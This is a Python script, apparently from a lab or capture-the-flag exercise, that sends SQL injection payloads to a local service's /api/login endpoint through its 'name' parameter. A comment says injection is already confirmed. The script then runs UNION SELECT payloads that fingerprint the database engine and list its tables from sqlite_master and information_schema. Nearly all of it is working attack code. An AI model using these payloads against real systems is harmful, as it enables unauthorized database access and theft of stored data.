import urllib.request
from urllib.parse import quote

base = "http://127.0.0.1:26785"

# name param injection confirmed: ' UNION SELECT 'a'-- returns 'a'
# Now let's explore the database

tests = [
    # Check SQLite version
    ("test", "' UNION SELECT sqlite_version()--", "version"),
    # Check current database
    ("test", "' UNION SELECT database()--", "mysql-db"),
    # Try PostgreSQL
    ("test", "' UNION SELECT version()--", "pg-version"),
    # List tables - SQLite
    ("test", "' UNION SELECT name FROM sqlite_master WHERE type='table'--", "sqlite-tables"),
    # List tables - MySQL
    ("test", "' UNION SELECT table_name FROM information_schema.tables--", "mysql-tables"),
    # Try double-read
    ("test", "' UNION SELECT (SELECT group_concat(name) FROM sqlite_master WHERE type='table')--", "sqlite-tables-all"),
]

for u, n, desc in tests:
    url = f"{base}/api/login?user={quote(u)}&name={quote(n)}"
    try:
        req = urllib.request.urlopen(url, timeout=5)
        body = req.read().decode()
        print(f"[{desc:30s}] len={len(body):3d} body={body!r}")
    except Exception as e:
        print(f"[{desc:30s}] ERROR: {e}")

